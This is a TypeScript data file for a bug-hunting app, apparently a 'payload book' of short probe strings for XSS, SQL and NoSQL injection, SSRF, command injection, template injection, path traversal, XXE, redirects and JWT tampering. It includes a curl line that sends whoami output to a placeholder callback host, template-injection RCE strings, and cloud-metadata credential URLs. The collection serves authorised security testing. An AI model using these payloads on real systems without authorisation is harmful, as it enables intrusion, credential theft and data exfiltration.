// A compact, copy-ready payload book for live bug hunting — so you don't have
// to leave the engagement to go dig a payload out of a cheat sheet. Grouped by
// the same vuln-class ids the map/taxonomy use (lib/taxonomy.ts), so a class
// page can deep-link straight to its section with /payloads#<id>.
//
// These are standard, widely-documented first-probe test strings (the kind you
// fire at YOUR OWN authorised targets to confirm a class is reachable), not
// weaponised exploits. Keep them short and universal; the goal is "paste, see
// if it reflects / errors / calls back", then escalate by hand.

export type Payload = { label: string; code: string; note?: string };
export type PayloadGroup = { id: string; name: string; blurb: string; items: Payload[] };

export const PAYLOADS: PayloadGroup[] = [
  {
    id: "XSS",
    name: "Cross-Site Scripting",
    blurb: "Reflection probes first; confirm the context (HTML, attribute, JS) before building the real vector.",
    items: [
      { label: "Canary (does it reflect?)", code: `'"><xss>` },
      { label: "Classic img onerror", code: `<img src=x onerror=alert(document.domain)>` },
      { label: "SVG onload", code: `<svg/onload=alert(document.domain)>` },
      { label: "Attribute break-out", code: `" autofocus onfocus=alert(document.domain) x="` },
      { label: "JS string break-out", code: `'-alert(document.domain)-'` },
      { label: "Body/event handler", code: `<body onpageshow=alert(document.domain)>` },
      { label: "Polyglot", code: `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>`, note: "Fires in many contexts at once — good for narrowing." },
      { label: "Markdown/href", code: `[click](javascript:alert(document.domain))` },
    ],
  },
  {
    id: "SQLI",
    name: "SQL Injection",
    blurb: "Break the query, then prove it: error → boolean → time-based. Confirm before sqlmap.",
    items: [
      { label: "Error canary", code: `'` },
      { label: "Boolean true/false", code: `' OR '1'='1` },
      { label: "Comment out rest", code: `' OR 1=1-- -` },
      { label: "Time-based (MySQL)", code: `' OR SLEEP(5)-- -` },
      { label: "Time-based (Postgres)", code: `'; SELECT pg_sleep(5)-- -` },
      { label: "Time-based (MSSQL)", code: `'; WAITFOR DELAY '0:0:5'-- -` },
      { label: "UNION column probe", code: `' UNION SELECT NULL-- -`, note: "Add NULLs until it stops erroring to count columns." },
      { label: "Numeric context", code: `1 OR 1=1` },
    ],
  },
  {
    id: "NOSQL",
    name: "NoSQL Injection",
    blurb: "For Mongo-style backends — operator injection in JSON bodies and query params.",
    items: [
      { label: "Auth bypass (JSON)", code: `{"username": {"$ne": null}, "password": {"$ne": null}}` },
      { label: "Always-true (param)", code: `username[$ne]=&password[$ne]=` },
      { label: "Regex match", code: `{"username": {"$regex": "^admin"}}` },
      { label: "Where injection", code: `{"$where": "sleep(5000)"}`, note: "Time-based confirm." },
    ],
  },
  {
    id: "SSRF",
    name: "Server-Side Request Forgery",
    blurb: "Prove outbound first with a callback host, then pivot to internal/metadata.",
    items: [
      { label: "Callback (use your OAST host)", code: `http://YOUR-OAST-HOST/`, note: "Swap in your interactsh/Burp Collaborator domain." },
      { label: "Localhost", code: `http://127.0.0.1/` },
      { label: "AWS IMDSv1 metadata", code: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` },
      { label: "GCP metadata", code: `http://metadata.google.internal/computeMetadata/v1/`, note: "Needs header Metadata-Flavor: Google." },
      { label: "Localhost bypass (decimal)", code: `http://2130706433/` },
      { label: "Localhost bypass (IPv6)", code: `http://[::1]/` },
      { label: "DNS-rebind style host", code: `http://127.0.0.1.nip.io/` },
    ],
  },
  {
    id: "RCE",
    name: "Command Injection / RCE",
    blurb: "Confirm execution with a delay or a callback before anything louder.",
    items: [
      { label: "Separator + id", code: `; id` },
      { label: "Pipe", code: `| id` },
      { label: "Backticks", code: "`id`" },
      { label: "Sub-shell", code: `$(id)` },
      { label: "Time-based confirm", code: `; sleep 5` },
      { label: "Windows", code: `& whoami` },
      { label: "OAST callback", code: `; curl http://YOUR-OAST-HOST/$(whoami)`, note: "Exfil the output via DNS/HTTP to your collaborator." },
    ],
  },
  {
    id: "SSTI",
    name: "Server-Side Template Injection",
    blurb: "Send the math probe first — if 49 renders, find the engine, then escalate.",
    items: [
      { label: "Engine probe", code: `\${7*7}` },
      { label: "Alt syntax probe", code: `{{7*7}}` },
      { label: "Twig/Jinja detect", code: `{{7*'7'}}`, note: "7777777 = Jinja2, 49 = Twig." },
      { label: "Jinja2 RCE", code: `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` },
      { label: "Freemarker RCE", code: `<#assign ex="freemarker.template.utility.Execute"?new()>\${ex("id")}` },
    ],
  },
  {
    id: "TRAV",
    name: "Path Traversal / LFI",
    blurb: "Climb to a known file; try encodings and wrappers when naive dots are filtered.",
    items: [
      { label: "Unix passwd", code: `../../../../etc/passwd` },
      { label: "URL-encoded", code: `..%2f..%2f..%2f..%2fetc%2fpasswd` },
      { label: "Double-encoded", code: `..%252f..%252f..%252fetc%252fpasswd` },
      { label: "Null-byte (legacy)", code: `../../../../etc/passwd%00` },
      { label: "Windows", code: `..\\..\\..\\..\\windows\\win.ini` },
      { label: "PHP filter wrapper", code: `php://filter/convert.base64-encode/resource=index.php` },
    ],
  },
  {
    id: "INJ",
    name: "XXE / CRLF / Header Injection",
    blurb: "XML external entities, request-splitting, and header break-outs.",
    items: [
      { label: "XXE file read", code: `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` },
      { label: "XXE OOB", code: `<!DOCTYPE r [<!ENTITY % p SYSTEM "http://YOUR-OAST-HOST/x.dtd">%p;]>`, note: "Blind XXE via external DTD." },
      { label: "CRLF injection", code: `%0d%0aSet-Cookie:%20injected=1` },
      { label: "Host header", code: `Host: YOUR-OAST-HOST`, note: "Password-reset poisoning / routing abuse." },
    ],
  },
  {
    id: "IDOR",
    name: "IDOR / Access Control",
    blurb: "Not a string — a method. Swap ids, roles, and tenants; replay another user's request.",
    items: [
      { label: "Increment/decrement id", code: `/api/v1/users/1337  →  /api/v1/users/1336` },
      { label: "Numeric → other tenant", code: `GET /orders/{id}  with victim's id, your session` },
      { label: "Method swap", code: `GET → PUT/DELETE on the same resource` },
      { label: "Parameter pollution", code: `?user_id=me&user_id=victim` },
      { label: "GUID in body", code: `{"account_id":"<victim-guid>"}`, note: "Guessable/leaked GUIDs still count." },
    ],
  },
  {
    id: "REDIR",
    name: "Open Redirect",
    blurb: "Confirm the redirect leaves the origin; chain into SSRF/OAuth-token theft where it matters.",
    items: [
      { label: "Bare host", code: `//evil.example` },
      { label: "Scheme-relative", code: `https://evil.example` },
      { label: "Backslash trick", code: `/\\evil.example` },
      { label: "Whitelist bypass (@)", code: `https://target.com@evil.example` },
      { label: "Whitelist bypass (subdomain)", code: `https://evil.example/target.com` },
    ],
  },
  {
    id: "CONF",
    name: "CORS / Clickjacking",
    blurb: "Misconfig probes — origin reflection and frameability.",
    items: [
      { label: "CORS origin reflection", code: `Origin: https://evil.example`, note: "Win if the response reflects it in Access-Control-Allow-Origin with credentials." },
      { label: "CORS null origin", code: `Origin: null` },
      { label: "Clickjacking PoC", code: `<iframe src="https://TARGET" style="opacity:.1"></iframe>`, note: "Only matters on sensitive, state-changing pages." },
    ],
  },
  {
    id: "AUTH",
    name: "Auth / JWT",
    blurb: "Token and session tampering starting points.",
    items: [
      { label: "JWT alg:none", code: `{"alg":"none","typ":"JWT"}`, note: "Re-sign with an empty signature; test if accepted." },
      { label: "JWT alg confusion", code: `HS256 signed with the public RSA key`, note: "RS256→HS256 downgrade." },
      { label: "Password-reset host poison", code: `Host: YOUR-OAST-HOST` },
      { label: "Session fixation", code: `set a known session id pre-login, see if it survives` },
    ],
  },
];

export const payloadGroup = (id: string) => PAYLOADS.find((g) => g.id === id.toUpperCase());
